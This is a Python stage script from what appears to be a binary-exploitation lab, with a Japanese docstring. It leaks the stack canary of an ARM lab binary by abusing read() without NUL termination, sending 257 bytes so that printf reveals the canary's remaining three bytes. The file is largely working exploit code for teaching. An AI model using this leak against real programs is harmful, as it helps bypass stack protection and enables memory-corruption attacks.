"""入力 API が `read(2)` だと、canary がそのまま漏れる（Lv6）。

題材は `hello_armhf_read_def`（`read(0, buf, 512)` で読み、`printf("%s\n", buf)` で返す。
canary 有効 / PIE / NX / full RELRO）。`scanf("%s")` は読み込んだトークンを必ず NUL 終端するが、
`read` は NUL 終端しない。だから buf の先（canary と保存レジスタ）まで printf が読んでしまう。

実測した2段階の証拠:

  1. **256 バイトだけ送る** → `printf` は buf+256（canary の1バイト目）で止まる。
     出力はちょうど 257 バイト（256 + `\n`）。canary の下位バイトが 0x00 だから。
  2. **257 バイト送る**（canary の下位バイトを 'A' で上書き）→ 止まらずに3バイト伸びて、
     **canary の残り3バイトが漏れる**。

canary は `0x00 | (漏れた3バイト << 8)` で組み立てる。
"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(6).encode()
BUF = 256


def leak(n: int) -> bytes:
    io = spawn("hello_armhf_read_def")
    io.send(b"A" * n)
    io.shutdown("send")
    out = io.recvall(timeout=6)
    io.close()
    return out


def run() -> bool:
    # 1) 256 バイト: canary の下位 0x00 で止まる
    out = leak(BUF)
    if len(out) != BUF + 1:
        log.failure(f"256 バイトで止まらない（出力 {len(out)} バイト）")
        return False
    log.info(f"256 バイト → 出力 {len(out)} バイト（canary の下位 0x00 で止まった）")

    # 2) 257 バイト: 下位バイトを潰すと canary の残りが漏れる
    out = leak(BUF + 1)
    if len(out) < BUF + 4:
        log.failure(f"257 バイトでも漏れが伸びない（出力 {len(out)} バイト）")
        return False
    tail = out[BUF:BUF + 4]
    if tail[0] != ord("A"):
        log.failure(f"下位バイトの上書きが見えない: {tail.hex()}")
        return False
    rest = out[BUF + 1:BUF + 4]
    canary = int.from_bytes(b"\x00" + rest, "little")
    if rest == b"\x00\x00\x00":
        log.failure("canary の残りが 0（漏れていない）")
        return False
    log.info(f"257 バイト → canary = {canary:#010x}（残り3バイト {rest.hex()} が漏れた）")

    print(MARKER.decode())
    return True
